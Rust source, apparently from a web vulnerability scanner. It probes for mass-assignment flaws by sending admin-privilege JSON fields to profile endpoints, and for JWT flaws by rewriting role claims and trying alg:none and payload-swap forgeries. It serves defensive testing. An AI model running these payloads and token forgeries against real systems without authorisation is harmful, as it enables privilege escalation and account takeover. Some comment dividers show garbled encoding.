// Ã¢â€â‚¬Ã¢â€â‚¬ Mass Assignment Probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_mass_assignment(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Marker that should NOT appear in legitimate responses
    let marker = "rulescan_masstest_marker";

    // JSON payload with privilege escalation fields
    let priv_payload = serde_json::json!({
        "role": "admin",
        "roles": ["admin"],
        "isAdmin": true,
        "is_admin": true,
        "admin": true,
        "role_check": marker,
        "permissions": ["*"],
        "privileged": true,
        "group": "admins",
        "access_level": 9999,
        "user_type": "admin",
        "account_type": "superuser",
    });

    // Well-known profile / user-update endpoints
    let profile_paths = [
        "/api/users/me",
        "/api/user",
        "/api/profile",
        "/api/me",
        "/api/account",
        "/api/self",
        "/user/profile",
        "/profile",
        "/account",
        "/api/v1/users/me",
        "/api/v2/users/me",
    ];

    let mut endpoints: Vec<String> = Vec::new();
    // From crawled URLs Ã¢â‚¬â€ API paths
    for url in crawled_urls {
        let p = url.path().to_lowercase();
        if p.starts_with("/api/")
            || p.contains("profile")
            || p.contains("account")
            || p.contains("user")
            || p.contains("setting")
        {
            endpoints.push(url.to_string());
        }
    }
    // Form actions (POST endpoints)
    for url in form_actions {
        endpoints.push(url.to_string());
    }
    // Known paths
    for path in &profile_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        url.set_query(None);
        endpoints.push(url.to_string());
    }
    endpoints.dedup();
    endpoints.truncate(15);

    let payload_str = priv_payload.to_string();

    for endpoint in &endpoints {
        for method in &[Method::PUT, Method::PATCH, Method::POST] {
            let Ok(resp) = client
                .request(method.clone(), endpoint.as_str())
                .header("content-type", "application/json")
                .body(payload_str.clone())
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            // Skip hard-fail responses
            if status == 404 || status == 405 || status == 415 {
                continue;
            }

            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];
            let body_lower = body_str.to_lowercase();

            // Marker reflected -> server accepted our injected fields, but an
            // echo alone does not prove persistence (some APIs echo the request
            // body back as confirmation without applying extra fields), so
            // confirm with a follow-up GET before treating this as high confidence.
            if body_str.contains(marker) {
                let mut confirmed_persisted = false;
                if let Ok(follow_resp) = client.get(endpoint.as_str()).send().await {
                    if let Ok(follow_bytes) = follow_resp.bytes().await {
                        let follow_body = String::from_utf8_lossy(
                            &follow_bytes[..follow_bytes.len().min(max_body_bytes)],
                        )
                        .to_lowercase();
                        confirmed_persisted = follow_body.contains("\"role\":\"admin\"")
                            || follow_body.contains("\"isadmin\":true")
                            || follow_body.contains("\"is_admin\":true")
                            || follow_body.contains("\"admin\":true");
                    }
                }
                let (confidence, evidence) = if confirmed_persisted {
                    (
                        "high",
                        format!(
                            "Mass assignment: marker field 'role_check={marker}' reflected in response and admin role confirmed persisted via follow-up GET (HTTP {status})"
                        ),
                    )
                } else {
                    (
                        "medium",
                        format!(
                            "Mass assignment: marker field 'role_check={marker}' echoed back in response (HTTP {status}), but a follow-up GET did not confirm the privilege fields were actually persisted - verify manually before treating as confirmed"
                        ),
                    )
                };
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: confidence.to_string(),
                    url: endpoint.clone(),
                    parameter: Some(format!("{method} /role,isAdmin,admin")),
                    location: "JSON request body".to_string(),
                    evidence,
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format!("{method} {endpoint}\n\n{payload_str}")),
                    evidence_response: Some(format!("HTTP {status}\n\n{}", sample(body_str, 2000))),
                });
                return findings;
            }

            // Admin role reflected back in 200 response
            if status == 200
                && (body_lower.contains("\"role\":\"admin\"")
                    || body_lower.contains("\"isadmin\":true")
                    || body_lower.contains("\"is_admin\":true")
                    || body_lower.contains("\"admin\":true"))
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: endpoint.clone(),
                    parameter: Some(format!("{method} /role,isAdmin")),
                    location: "JSON response body".to_string(),
                    evidence: format!(
                        "Possible mass assignment: {method} with admin role fields Ã¢â€ â€™ HTTP {status}, response contains privileged role indicator: {}",
                        sample(body_str, 150)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format!("{method} {endpoint}\n\n{payload_str}")),
                    evidence_response: Some(format!(
                        "HTTP {status}\n\n{}",
                        sample(body_str, 2000)
                    )),
                });
                return findings;
            }

            // Status escalation: previously 403, now 200 with role payload
            if status == 200 {
                // Check if the same endpoint returns 403/401 without the privilege payload
                let Ok(check_resp) = client
                    .request(method.clone(), endpoint.as_str())
                    .header("content-type", "application/json")
                    .body("{}")
                    .send()
                    .await
                else {
                    continue;
                };
                let check_status = check_resp.status().as_u16();
                if check_status == 403 || check_status == 401 {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "medium".to_string(),
                        url: endpoint.clone(),
                        parameter: Some(format!("{method} /role,isAdmin,permissions")),
                        location: "HTTP status differential".to_string(),
                        evidence: format!(
                            "Mass assignment auth bypass: empty body Ã¢â€ â€™ {check_status}, body with privilege fields (role=admin,isAdmin=true) Ã¢â€ â€™ {status}"
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                        evidence_request: Some(format!(
                            "Control: {method} {endpoint}\n{{}}\n\nPayload: {method} {endpoint}\n\n{payload_str}"
                        )),
                        evidence_response: Some(format!(
                            "Control -> HTTP {check_status}\nPayload -> HTTP {status}\n\n{}",
                            sample(body_str, 2000)
                        )),
                    });
                    return findings;
                }
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ JWT Role / Permission Claim Tampering Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_jwt_role_tamper(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let jwt_regex = regex_jwt();

    // Probe pages for JWTs in Set-Cookie or response body
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter().take(8));

    for url in candidates {
        // Make request and collect response headers + body
        let Ok(resp) = client.get(url.as_str()).send().await else {
            continue;
        };
        let headers = resp.headers().clone();

        // Try to find JWT in Set-Cookie headers
        let mut found_jwt: Option<String> = None;
        let mut jwt_source = String::new();

        for (hname, hval) in &headers {
            if hname.as_str().eq_ignore_ascii_case("set-cookie") {
                let cookie_str = hval.to_str().unwrap_or("");
                if let Some(m) = jwt_regex.find(cookie_str) {
                    found_jwt = Some(m.as_str().to_string());
                    let cookie_name = cookie_str.split('=').next().unwrap_or("cookie");
                    jwt_source = format!("Set-Cookie: {cookie_name}");
                    break;
                }
            }
        }

        // Fall back to body
        if found_jwt.is_none() {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            if let Some(m) = jwt_regex.find(&body[..cap]) {
                found_jwt = Some(m.as_str().to_string());
                jwt_source = "response body".to_string();
            }
        }

        let Some(jwt) = found_jwt else { continue };

        let parts: Vec<&str> = jwt.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }

        // Decode payload
        let Ok(payload_bytes) = base64_url_decode(parts[1]) else {
            continue;
        };
        let Ok(payload_str) = String::from_utf8(payload_bytes) else {
            continue;
        };
        let Ok(mut payload) = serde_json::from_str::<serde_json::Value>(&payload_str) else {
            continue;
        };

        // Modify role/privilege fields
        if !tamper_jwt_roles(&mut payload) {
            continue;
        }

        let new_payload_b64 = base64_url_encode(payload.to_string().as_bytes());

        // Technique A: alg:none Ã¢â‚¬â€ no signature required
        let none_header = base64_url_encode(b"{\"alg\":\"none\",\"typ\":\"JWT\"}");
        let tampered_none = format!("{none_header}.{new_payload_b64}.");

        // Technique B: keep original header + sig, only swap payload (detects missing sig check)
        let tampered_payload_swap = format!("{}.{new_payload_b64}.{}", parts[0], parts[2]);

        // Get baseline response for comparison
        let Ok(baseline) = client.get(url.as_str()).send().await else {
            continue;
        };
        let baseline_status = baseline.status().as_u16();
        let baseline_body = baseline.text().await.unwrap_or_default();

        for (tampered, technique) in &[
            (tampered_none, "alg:none with escalated role claims"),
            (
                tampered_payload_swap,
                "original header/sig, modified payload",
            ),
        ] {
            // Try as Authorization: Bearer
            let Ok(resp) = client
                .get(url.as_str())
                .header("Authorization", format!("Bearer {tampered}"))
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];

            // Flag if tampered JWT is accepted (200) and returns different/more content
            let content_grew = body_str.len() > baseline_body.len() + 100;
            let new_admin_content = body_str.to_lowercase().contains("admin")
                && !baseline_body.to_lowercase().contains("admin");

            if status == 200 && (content_grew || new_admin_content) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some("Authorization: Bearer (tampered JWT)".to_string()),
                    location: format!("JWT found in {jwt_source}"),
                    evidence: format!(
                        "JWT role tampering ({technique}): modified JWT accepted, response differs from baseline (baseline: {baseline_status}/{} bytes, tampered: {status}/{} bytes)",
                        baseline_body.len(),
                        body_str.len()
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format!(
                        "GET {}\nAuthorization: Bearer <tampered JWT>\nTechnique: {technique}",
                        url
                    )),
                    evidence_response: Some(format_probe_response(status, &headers, body_str, 2000)),
                });
                return findings;
            }
        }
    }

    findings
}

fn tamper_jwt_roles(payload: &mut serde_json::Value) -> bool {
    let mut modified = false;
    let role_fields = [
        "role",
        "roles",
        "group",
        "groups",
        "permission",
        "permissions",
        "scope",
        "scopes",
        "access_level",
        "privilege",
        "type",
        "user_type",
    ];
    let bool_priv_fields = [
        "isAdmin",
        "is_admin",
        "admin",
        "superuser",
        "is_superuser",
        "privileged",
    ];

    if let Some(obj) = payload.as_object_mut() {
        for field in &role_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_string() {
                    *val = serde_json::Value::String("admin".to_string());
                    modified = true;
                } else if val.is_array() {
                    *val = serde_json::json!(["admin"]);
                    modified = true;
                } else if val.is_number() {
                    *val = serde_json::Value::Number(9999.into());
                    modified = true;
                }
            }
        }
        for field in &bool_priv_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_boolean() {
                    *val = serde_json::Value::Bool(true);
                    modified = true;
                }
            }
        }
        // If no privilege fields found, inject them
        if !modified {
            obj.insert("role".to_string(), serde_json::json!("admin"));
            obj.insert("isAdmin".to_string(), serde_json::json!(true));
            modified = true;
        }
    }

    modified
}
